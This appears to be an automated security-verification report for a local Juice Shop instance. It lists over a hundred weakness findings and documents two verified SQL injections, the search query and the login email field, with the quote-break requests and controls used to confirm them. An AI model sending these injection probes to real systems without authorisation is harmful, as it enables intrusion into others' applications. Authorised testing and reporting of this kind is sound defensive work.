# Verification report

- **Target:** http://127.0.0.1:32768 (local) · build unknown
- **Assessment:** /home/runner/work/appsec-analyzer-test/appsec-analyzer-test/results/juice-shop/appsec-assessment-juice-shop-standard.yaml · [the Analyzer's report](../../../../../../results/juice-shop/appsec-assessment-juice-shop-standard.html)
- **Run:** 2026-12-06 15:53 UTC · AppSec Verifier 0.1.0a1 (3c9d039b, 2026-12-06) · model claude-sonnet-5-5
- **Mode:** intrusive, writes allowed; what the test created stays on the target
- **Scope:** scope file of appsec-analyzer-test suite
- **Authorisation:** confirmed (ci-flag) at 2026-12-06 15:53 UTC
- **Evidence:** the proofs of concept and screenshots may show target data; review before sharing.

## Summary

🟥 **4 verified** · 🟨 11 undecided · ▫ 99 not tested · 114 of 114 findings selected · no rating changed

### SQL injection · 2 of 2 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** | [T-008](#t-008) · SQL injection in product search query — routes/search.ts:23 | 🔴 Critical | A syntax break in the declared input raised a backend engine error that its balanced counterpart did not. |
| 🟥 **Verified (2 variants)** | [T-013](#t-013) · SQL injection in login query — routes/login.ts:34 | 🔴 Critical | A syntax break in the declared input raised a backend engine error that its balanced counterpart did not. |

### NoSQL injection · 0 of 3 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟨 Undecided | [T-031](#t-031) · NoSQL $where injection in product reviews — routes/showProductReviews.ts:36 | 🟠 High | No proof: the test ran, but the true predicates produced an empty observation; choose a signal present when the condition holds. |
| 🟨 Undecided | [T-032](#t-032) · NoSQL $where injection in order tracking — routes/trackOrder.ts:18 | 🟠 High | Agent's assessment: Source confirms id is spliced into a $where JS predicate without sanitization when the challenge flag is off (step 1), and route mapping is confirmed (step 5). |
| 🟨 Undecided | [T-091](#t-091) · NoSQL operator injection in review like — routes/likeProductReviews.ts:35 | 🟡 Medium | No proof: the test ran, but the controls stopped at step 15, where control 'baseline #1' got no answer. |

### Cross-Site Scripting (XSS) · 2 of 10 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** | [T-038](#t-038) · DOM XSS — search-result.component.html:11 | 🟠 High | The injected script ran in the browser. |
| 🟥 **Verified** | [T-040](#t-040) · Search query parameter rendered as trusted HTML — search-result.component.ts:146 | 🟠 High | The injected script ran in the browser. |
| 🟨 Undecided | [T-035](#t-035) · Stored DOM XSS — about.component.ts:120 | 🟠 High | Agent's assessment: The source confirms the sink: about.component.ts:120 concatenates feedback comment into HTML and calls bypassSecurityTrustHtml before binding via [innerHTML], consistent with a stored DOM XSS if a fee |
| 🟨 Undecided | [T-036](#t-036) · Stored XSS — administration.component.ts:92 | 🟠 High | Agent's assessment: Source review confirms feedback.comment passes through a sanitizer whose active branch depends on challenge-flag state (security.sanitizeHtml vs security.sanitizeSecure in models/feedback.ts), and the |
| 🟨 Undecided | [T-037](#t-037) · DOM XSS — data-export.component.ts:72 | 🟠 High | Agent's assessment: The finding concerns document.write of userData (username/email/memories/orders/reviews) returned by POST /rest/user/data-export. |
| 🟨 Undecided | [T-039](#t-039) · Product descriptions rendered as trusted HTML — search-result.component.ts:113 | 🟠 High | Agent's assessment: The finding states the write path and server-side sanitization for product descriptions were not shown. |
| 🟨 Undecided | [T-093](#t-093) · DOM XSS — last-login-ip.component.ts:40 | 🟡 Medium | Agent's assessment: The sink at last-login-ip.component.ts:40 uses bypassSecurityTrustHtml on payload.data.lastLoginIp from the decoded JWT, which would execute injected HTML/script if the stored value contains markup. |
| 🟨 Undecided | [T-094](#t-094) · Tracked order ID rendered as trusted HTML — track-result.component.ts:49 | 🟡 Medium | Model refused to answer: Claude CLI call failed: model_refused (cyber, exit 1). Another model (--model) or a new run may get further. |
| 🟨 Undecided | [T-095](#t-095) · Product description stored without sanitization — models/product.ts:54 | 🟡 Medium | Agent's assessment: The finding concerns models/product.ts:54 where the description setter skips sanitization when restfulXssChallenge is enabled. |
| 🟨 Undecided | [T-096](#t-096) · User email and username setters skip sanitization — models/user.ts:60 | 🟡 Medium | Limit reached: the run's time limit; raise it with --max-duration. |

🟥 verified, also without exploit · 🟨 undecided · ⬜ not verified: the tested requests did not show the weakness, which does not mean it is absent · ▫ not tested. Severity as in the assessment: 🔴 Critical, 🟠 High, 🟡 Medium, 🟢 Low.

### Not tested

| Finding | Severity | Why not tested |
| --- | --- | --- |
| <a id="t-001"></a>T-001 · Systemic IDOR Trusted Owner ID | 🔴 Critical | the run's time limit was reached by an earlier finding |
| <a id="t-007"></a>T-007 · Passkey login issues session without verified assertion — routes/passkey.ts:222 | 🔴 Critical | no test method for CWE-287 |
| <a id="t-070"></a>T-070 · Unauthenticated SecurityAnswers create accepts body UserId — server.ts:538 | 🔴 Critical | no test method for CWE-915 |
| <a id="t-071"></a>T-071 · Hardcoded JWT signing private key — lib/insecurity.ts:21 | 🔴 Critical | no test method for CWE-798 |
| <a id="t-002"></a>T-002 · Security Question Password Reset | 🟠 High | no test method for CWE-640 |
| <a id="t-003"></a>T-003 · Session Token Stored in localStorage | 🟠 High | no test method for CWE-922 |
| <a id="t-004"></a>T-004 · Basket ownership checks missing across basket, coupon and order routes | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-005"></a>T-005 · Missing ownership checks on object routes | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-016"></a>T-016 · JWT verification without algorithm pinning | 🟠 High | no test method for CWE-347 |
| <a id="t-017"></a>T-017 · Password change skips current password check — routes/changePassword.ts:39 | 🟠 High | no test method for CWE-620 |
| <a id="t-018"></a>T-018 · Non-cryptographic RNG for a secret/token — lib/insecurity.ts:53 | 🟠 High | no test method for CWE-330 |
| <a id="t-019"></a>T-019 · JWT decode used without signature verification — lib/insecurity.ts:56 | 🟠 High | no test method for CWE-345 |
| <a id="t-021"></a>T-021 · Password reset | 🟠 High | no test method for CWE-640 |
| <a id="t-022"></a>T-022 · OAuth implicit flow without state or token validation — login.component.ts:173 | 🟠 High | no test method for CWE-345 |
| <a id="t-023"></a>T-023 · Predictable password derived from OAuth email — oauth.component.ts:31 | 🟠 High | no test method for CWE-1391 |
| <a id="t-024"></a>T-024 · Path traversal — routes/dataErasure.ts:104 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-025"></a>T-025 · Zip slip path traversal in complaint upload extraction — routes/fileUpload.ts:34 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-026"></a>T-026 · Code injection — routes/userProfile.ts:65 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-027"></a>T-027 · XML external entity processing enabled — lib/xml.ts:35 | 🟠 High | no test method for CWE-611 |
| <a id="t-028"></a>T-028 · Basket item update lacks ownership check — routes/basketItems.ts:68 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-033"></a>T-033 · Template injection — routes/userProfile.ts:90 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-034"></a>T-034 · Unsalted MD5 password hashing and hardcoded HMAC key — lib/insecurity.ts:41 | 🟠 High | no test method for CWE-916 |
| <a id="t-041"></a>T-041 · Unauthenticated memories listing joins full user records — routes/memory.ts:24 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-042"></a>T-042 · Unauthenticated access to server log files — server.ts:306 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-043"></a>T-043 · Encryption key directory served to anonymous users — routes/keyServer.ts:14 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-044"></a>T-044 · Unauthenticated directory listing of keys and logs — server.ts:300 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-045"></a>T-045 · Whole key, log and quarantine directories served — routes/keyServer.ts:14 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-046"></a>T-046 · XML external entities enabled when parsing uploads — lib/xml.ts:38 | 🟠 High | no test method for CWE-611 |
| <a id="t-048"></a>T-048 · Hardcoded TLS private key in Terraform configuration | 🟠 High | no test method for CWE-798 |
| <a id="t-049"></a>T-049 · Server-side request forgery in profile — routes/profileImageUrlUpload.ts:24 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-050"></a>T-050 · User list exposed to any authenticated caller — server.ts:638 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-051"></a>T-051 · Session token stored in localStorage and script-set — login.component.ts:150 | 🟠 High | needs the session cookie to check: session_checks in a scope file |
| <a id="t-052"></a>T-052 · Password hashing with unsalted MD5 and no strength policy — models/user.ts:73 | 🟠 High | no test method for CWE-916 |
| <a id="t-053"></a>T-053 · Request-supplied orderLinesData evaluated by notevil — routes/b2bOrder.ts:23 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-054"></a>T-054 · Server-side eval of stored username in profile page — routes/userProfile.ts:65 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-055"></a>T-055 · Basket item add accepts foreign basket id — routes/basketItems.ts:37 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-056"></a>T-056 · Passkey registration overwrites another user's — routes/passkey.ts:142 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-057"></a>T-057 · Review update lacks ownership check — routes/updateProductReviews.ts:18 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-058"></a>T-058 · Basket item routes lack ownership check — server.ts:389 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-059"></a>T-059 · Users API exposes every account to any authenticated user — server.ts:395 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-063"></a>T-063 · Key and log files served without authorization — server.ts:301 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-064"></a>T-064 · Anonymous registration can set privileged role on POST /api/Users | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-065"></a>T-065 · Any logged-in user can delete any feedback — server.ts:391 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-066"></a>T-066 · Any authenticated user can create products — server.ts:399 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-067"></a>T-067 · Product catalog writes lack authorization — server.ts:399 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-068"></a>T-068 · Hints update route is unguarded — server.ts:407 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-084"></a>T-084 · Third-party and CodeQL GitHub Actions referenced by mutable tags or branches | 🟠 High | no test method for CWE-829 |
| <a id="t-006"></a>T-006 · Floating Dependency Installs in Build Pipelines | 🟡 Medium | no test method for CWE-829 |
| <a id="t-072"></a>T-072 · Product review author is client-controlled — routes/createProductReviews.ts:26 | 🟡 Medium | no test method for CWE-290 |
| <a id="t-073"></a>T-073 · Hardcoded cookie signing secret — server.ts:319 | 🟡 Medium | no test method for CWE-798 |
| <a id="t-074"></a>T-074 · TOTP verification has no per-account attempt limit — server.ts:489 | 🟡 Medium | no test method for CWE-307 |
| <a id="t-075"></a>T-075 · Login endpoint has no attempt limiting — server.ts:633 | 🟡 Medium | no test method for CWE-307 |
| <a id="t-076"></a>T-076 · Token verify helper skips expiry and claim checks — lib/insecurity.ts:55 | 🟡 Medium | no test method for CWE-345 |
| <a id="t-077"></a>T-077 · Password reset accepts any non-empty password — routes/resetPassword.ts:26 | 🟡 Medium | no test method for CWE-521 |
| <a id="t-078"></a>T-078 · Redirect allowlist bypass | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-079"></a>T-079 · No server-side revocation of issued JWT session tokens — lib/insecurity.ts:52 | 🟡 Medium | no test method for CWE-613 |
| <a id="t-080"></a>T-080 · OAuth implicit flow without state parameter — login.component.ts:173 | 🟡 Medium | no test method for CWE-352 |
| <a id="t-081"></a>T-081 · Missing Container Image Signing — ci.yml:1 | 🟡 Medium | no test method for CWE-347 |
| <a id="t-082"></a>T-082 · Remote install script piped to shell in deploy job — ci.yml:352 | 🟡 Medium | no test method for CWE-494 |
| <a id="t-083"></a>T-083 · Untrusted npm Install/Postinstall Scripts Enabled | 🟡 Medium | no test method for CWE-506 |
| <a id="t-085"></a>T-085 · Container base images referenced by mutable tag | 🟡 Medium | no test method for CWE-829 |
| <a id="t-086"></a>T-086 · Wallet top-up accepts unvalidated amounts — routes/wallet.ts:27 | 🟡 Medium | no test method for CWE-20 |
| <a id="t-087"></a>T-087 · Cookie-authenticated state-changing routes lack — routes/updateUserProfile.ts:38 | 🟡 Medium | no test method for CWE-352 |
| <a id="t-088"></a>T-088 · Cookie-authenticated profile routes lack CSRF protection — server.ts:705 | 🟡 Medium | no test method for CWE-352 |
| <a id="t-089"></a>T-089 · Basket item update accepts client-set BasketId — routes/basketItems.ts:70 | 🟡 Medium | no test method for CWE-915 |
| <a id="t-090"></a>T-090 · Feedback creation accepts a body UserId for another user — server.ts:436 | 🟡 Medium | no test method for CWE-915 |
| <a id="t-092"></a>T-092 · Unauthenticated chat accepts client-supplied message — routes/chat.ts:207 | 🟡 Medium | no test method for CWE-1427 |
| <a id="t-097"></a>T-097 · Unauthenticated WebSocket Channel | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-098"></a>T-098 · Request body spread into template render with file — routes/dataErasure.ts:107 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-099"></a>T-099 · Image CAPTCHA answer returned to client — routes/imageCaptcha.ts:31 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-100"></a>T-100 · Prometheus metrics exposed without authentication — server.ts:769 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-101"></a>T-101 · Account enumeration — routes/securityQuestion.ts:15 | 🟡 Medium | no test method for CWE-204 |
| <a id="t-102"></a>T-102 · Security question endpoint reveals whether — routes/securityQuestion.ts:21 | 🟡 Medium | no test method for CWE-204 |
| <a id="t-103"></a>T-103 · FTP file allow-list bypass — routes/fileServer.ts:32 | 🟡 Medium | no test method for CWE-626 |
| <a id="t-104"></a>T-104 · Data export matches orders by masked e-mail — routes/dataExport.ts:33 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-105"></a>T-105 · Compute Resource With a Public IP Address | 🟡 Medium | no test method for CWE-668 |
| <a id="t-106"></a>T-106 · Session JWT cookie issued without HttpOnly — routes/updateUserProfile.ts:42 | 🟡 Medium | needs the session cookie to check: session_checks in a scope file |
| <a id="t-107"></a>T-107 · JWT payload embeds full user record including password hash — routes/login.ts:24 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-108"></a>T-108 · User list exposed to any authenticated user — routes/authenticatedUsers.ts:25 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-109"></a>T-109 · Session token cookie set without HttpOnly, Secure — lib/insecurity.ts:192 | 🟡 Medium | needs the session cookie to check: session_checks in a scope file |
| <a id="t-110"></a>T-110 · Passwords sent in GET query string on password change — user.service.ts:54 | 🟡 Medium | no test method for CWE-598 |
| <a id="t-111"></a>T-111 · OAuth access token passed in URL to userinfo — user.service.ts:68 | 🟡 Medium | no test method for CWE-598 |
| <a id="t-112"></a>T-112 · Payment card numbers stored in plaintext — models/card.ts:38 | 🟡 Medium | no test method for CWE-312 |
| <a id="t-113"></a>T-113 · Security answers hashed with static-key HMAC — models/securityAnswer.ts:45 | 🟡 Medium | no test method for CWE-798 |
| <a id="t-114"></a>T-114 · Fetched profile image stored without size — routes/profileImageUrlUpload.ts:30 | 🟡 Medium | no test method for CWE-409 |
| <a id="t-115"></a>T-115 · Chat endpoint has no request, output or rate bound — routes/chat.ts:204 | 🟡 Medium | no test method for CWE-770 |
| <a id="t-116"></a>T-116 · Unbounded wallet address set growth — routes/web3Wallet.ts:16 | 🟡 Medium | no test method for CWE-770 |
| <a id="t-117"></a>T-117 · Container Runs as Root — Dockerfile:1 | 🟡 Medium | no test method for CWE-250 |
| <a id="t-118"></a>T-118 · Missing Workflow Permissions Block | 🟡 Medium | no test method for CWE-732 |
| <a id="t-119"></a>T-119 · Review author taken from request body — routes/createProductReviews.ts:26 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-120"></a>T-120 · Order tracking lacks owner binding — routes/trackOrder.ts:18 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-121"></a>T-121 · Unauthenticated recycle lookup by id without owner check — server.ts:418 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-122"></a>T-122 · Deluxe upgrade succeeds with unrecognized payment mode — routes/deluxe.ts:43 | 🟡 Medium | no test method for CWE-841 |
| <a id="t-123"></a>T-123 · Any authenticated user can list all user accounts — server.ts:393 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-124"></a>T-124 · Any authenticated user can list all complaints — server.ts:411 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-125"></a>T-125 · Admin application configuration readable without role check — server.ts:644 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-126"></a>T-126 · Chatbot coupon tool lacks server-side limits — routes/chat.ts:185 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-127"></a>T-127 · Request body can set UserId on created records — server.ts:412 | 🟡 Medium | no test method for CWE-915 |
| <a id="t-149"></a>T-149 · User exceeds a limit or a one-time entitlement — routes/wallet.ts:27 | 🟡 Medium | no test method for CWE-840 |

## Tested findings

### SQL injection

<a id="t-008"></a>
#### 🟥 T-008 · SQL injection in product search query — routes/search.ts:23

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🔴 Critical, unchanged | CWE-89 · injection | not-reviewed | 2026-12-06 15:54 UTC | [F-008](../../../../../../results/juice-shop/appsec-assessment-juice-shop-standard.html#t-008) |

**What the test showed:** SQL injection through q, because only a syntax break in q makes the backend fail with an engine error.

- ✓ **Why this proves it:** Only the syntax break raised a backend engine error, its balanced counterpart did not, so the backend parses the input as code.
- ✓ **All steps:** balanced "'", steps 7, 13: no engine error; balanced '"', steps 9, 15: no engine error; balanced '`', steps 11, 17: no engine error; syntax break "'", steps 6, 12: engine error; syntax break '"', steps 8, 14: no engine error; syntax break '`', steps 10, 16: no engine error.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **6** | `GET /rest/products/search?q=apple%27` | anonymous | 500, 994 bytes |
| **7** | `GET /rest/products/search?q=apple%27%27` | anonymous | 200, 30 bytes |
| **8** | `GET /rest/products/search?q=apple%22` | anonymous | 200, 30 bytes |
| **9** | `GET /rest/products/search?q=apple%22%22` | anonymous | 200, 30 bytes |
| **10** | `GET /rest/products/search?q=apple%60` | anonymous | 200, 30 bytes |
| **11** | `GET /rest/products/search?q=apple%60%60` | anonymous | 200, 30 bytes |
| **12** | `GET /rest/products/search?q=apple%27` | anonymous | 500, 994 bytes |
| **13** | `GET /rest/products/search?q=apple%27%27` | anonymous | 200, 30 bytes |
| **14** | `GET /rest/products/search?q=apple%22` | anonymous | 200, 30 bytes |
| **15** | `GET /rest/products/search?q=apple%22%22` | anonymous | 200, 30 bytes |
| **16** | `GET /rest/products/search?q=apple%60` | anonymous | 200, 30 bytes |
| **17** | `GET /rest/products/search?q=apple%60%60` | anonymous | 200, 30 bytes |

##### Evidence images

![Evidence image evidence/T-008-ee642c554ebaae1c-sql-injection-in-product-search-query-http-1.png](evidence/T-008-ee642c554ebaae1c-sql-injection-in-product-search-query-http-1.png)

![Evidence image evidence/T-008-ee642c554ebaae1c-sql-injection-in-product-search-query-http-3.png](evidence/T-008-ee642c554ebaae1c-sql-injection-in-product-search-query-http-3.png)

![Evidence image evidence/T-008-ee642c554ebaae1c-sql-injection-in-product-search-query-explanation-2.png](evidence/T-008-ee642c554ebaae1c-sql-injection-in-product-search-query-explanation-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-008-ee642c554ebaae1c-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 6, whose answer is withheld or not kept; the excerpt of step 7, whose answer is withheld or not kept; the excerpt of step 8, whose answer is withheld or not kept; the excerpt of step 9, whose answer is withheld or not kept; the excerpt of step 10, whose answer is withheld or not kept; the excerpt of step 11, whose answer is withheld or not kept; the excerpt of step 12, whose answer is withheld or not kept; the excerpt of step 13, whose answer is withheld or not kept. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 14, 15, 16, 17.

```text
Test agent's account: The attacker sent an unbalanced single quote in q and got a 500 (flagged as an engine error by the Verifier's check of the withheld body). The balanced pair, double-quote and backtick variants returned 200. The source line routes/search.ts:23 supplies the concatenation claim, not these responses.
```

**Attack · step 6** · `GET /rest/products/search?q=apple%27` as anonymous → 500, 994 bytes

```text
Test agent: Unbalanced single quote in q gives a server error (engine error flagged by Verifier from withheld body)
Verifier's observation: engine error
⟦q=apple'⟧: Single unbalanced quote that breaks the string literal
```

```http
GET /rest/products/search?⟦q=apple'⟧ HTTP/1.1

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 7** · `GET /rest/products/search?q=apple%27%27` as anonymous → 200, 30 bytes

```text
Test agent: Balanced pair of single quotes works normally
Verifier's observation: no engine error
⟦q=apple''⟧: Balanced quotes, the control that does not break it
```

```http
GET /rest/products/search?⟦q=apple''⟧ HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 8** · `GET /rest/products/search?q=apple%22` as anonymous → 200, 30 bytes

```text
Test agent: Unbalanced double quote works normally
Verifier's observation: no engine error
```

```http
GET /rest/products/search?q=apple" HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 9** · `GET /rest/products/search?q=apple%22%22` as anonymous → 200, 30 bytes

```text
Test agent: Balanced double quotes work normally
Verifier's observation: no engine error
```

```http
GET /rest/products/search?q=apple"" HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 10** · `GET /rest/products/search?q=apple%60` as anonymous → 200, 30 bytes

```text
Test agent: Unbalanced backtick works normally
Verifier's observation: no engine error
```

```http
GET /rest/products/search?q=apple` HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 11** · `GET /rest/products/search?q=apple%60%60` as anonymous → 200, 30 bytes

```text
Test agent: Balanced backticks work normally
Verifier's observation: no engine error
```

```http
GET /rest/products/search?q=apple`` HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Attack · step 12** · `GET /rest/products/search?q=apple%27` as anonymous → 500, 994 bytes

```text
Test agent: Repeat: unbalanced single quote fails again
Verifier's observation: engine error
```

```http
GET /rest/products/search?q=apple' HTTP/1.1

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 13** · `GET /rest/products/search?q=apple%27%27` as anonymous → 200, 30 bytes

```text
Test agent: Repeat: balanced single quotes work
Verifier's observation: no engine error
```

```http
GET /rest/products/search?q=apple'' HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 15** (balanced '"') · `GET /rest/products/search?q=apple%22%22` as anonymous → 200, 30 bytes

```text
input, decoded: apple""
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%22%22⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 17** (balanced '`') · `GET /rest/products/search?q=apple%60%60` as anonymous → 200, 30 bytes

```text
input, decoded: apple``
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%60%60⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 14** (syntax break '"') · `GET /rest/products/search?q=apple%22` as anonymous → 200, 30 bytes

```text
input, decoded: apple"
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%22⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 16** (syntax break '`') · `GET /rest/products/search?q=apple%60` as anonymous → 200, 30 bytes

```text
input, decoded: apple`
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%60⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

Cross-run key `routes/search.ts|CWE-89` · files: `evidence/T-008-ee642c554ebaae1c-exchanges.json`, `evidence/T-008-ee642c554ebaae1c-poc.har`, `evidence/T-008-ee642c554ebaae1c-sql-injection-in-product-search-query-http-1.png`, `evidence/T-008-ee642c554ebaae1c-sql-injection-in-product-search-query-http-3.png`, `evidence/T-008-ee642c554ebaae1c-sql-injection-in-product-search-query-explanation-2.png` · [test details](#details-t-008)

<a id="t-013"></a>
#### 🟥 T-013 · SQL injection in login query — routes/login.ts:34 · variant variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🔴 Critical, unchanged | CWE-89 · injection | not-reviewed | 2026-12-06 15:56 UTC | [F-013](../../../../../../results/juice-shop/appsec-assessment-juice-shop-standard.html#t-013) |

**What the test showed:** SQL injection through email, because only a syntax break in email makes the backend fail with an engine error.

- ✓ **Why this proves it:** Only the syntax break raised a backend engine error, its balanced counterpart did not, so the backend parses the input as code.
- ✓ **All steps:** balanced "'", steps 6, 12: no engine error; balanced '"', steps 8, 14: no engine error; balanced '`', steps 10, 16: no engine error; syntax break "'", steps 5, 11: engine error; syntax break '"', steps 7, 13: no engine error; syntax break '`', steps 9, 15: no engine error.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **5** | `POST /rest/user/login` | anonymous | 500, 1449 bytes |
| **6** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **7** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **8** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **9** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **10** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **11** | `POST /rest/user/login` | anonymous | 500, 1449 bytes |
| **12** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **13** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **14** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **15** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **16** | `POST /rest/user/login` | anonymous | 401, 26 bytes |

##### Evidence images

![Evidence image evidence/T-013-7c48fd266c1f723e-sql-injection-in-login-query-http-1.png](evidence/T-013-7c48fd266c1f723e-sql-injection-in-login-query-http-1.png)

![Evidence image evidence/T-013-7c48fd266c1f723e-sql-injection-in-login-query-http-2.png](evidence/T-013-7c48fd266c1f723e-sql-injection-in-login-query-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-013-7c48fd266c1f723e-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 8, 9, 10, 13, 14, 15, 16.

```text
Test agent's account: Sending a single quote in the login email field breaks the raw SQL query (engine error), while a balanced double-quote causes the normal failed-login response, proving req.body.email is concatenated unescaped into the SQL WHERE clause at routes/login.ts:34 (the sink the finding names). This is the control-character probe the Verifier uses to confirm SQL injection before a full UNION/boolean explo…
```

**Attack · step 5** · `POST /rest/user/login` as anonymous → 500, 1449 bytes

```text
Test agent: Unauthenticated login POST with a single quote appended to the email, breaking the SQL string literal.
Verifier's observation: engine error
⟦email":"nonexistent_vrf03789013@example.com'"⟧: unbalanced quote injected into email, closing the SQL string literal early
```

```http
POST /rest/user/login HTTP/1.1

{"password":"[credential withheld]","⟦email":"nonexistent_vrf03789013@example.com'"⟧}

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 6** · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
Test agent: Same request with the quote balanced (escaped), restoring valid SQL syntax; used to isolate the quote's effect.
Verifier's observation: no engine error
⟦email":"nonexistent_vrf03789013@example.com''"⟧: balanced quote control, SQL syntax stays valid
```

```http
POST /rest/user/login HTTP/1.1

{"password":"[credential withheld]","⟦email":"nonexistent_vrf03789013@example.com''"⟧}

HTTP/1.1 401 Unauthorized

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 7** · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
Test agent: Same request with a double-quote instead of a single quote, a character with no special meaning in this SQL string cont…
Verifier's observation: no engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"[credential withheld]","email":"nonexistent_vrf03789013@example.com\""}

HTTP/1.1 401 Unauthorized

[answer withheld from models; kept for the operator in the HAR file]
```

**Attack · step 11** · `POST /rest/user/login` as anonymous → 500, 1449 bytes

```text
Test agent: Repeat of the single-quote break, confirming the engine error is reproducible, not a one-off glitch.
Verifier's observation: engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"[credential withheld]","email":"nonexistent_vrf03789013@example.com'"}

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 12** · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
Test agent: Repeat of the balanced single-quote control, confirming the stable non-error class.
Verifier's observation: no engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"[credential withheld]","email":"nonexistent_vrf03789013@example.com''"}

HTTP/1.1 401 Unauthorized

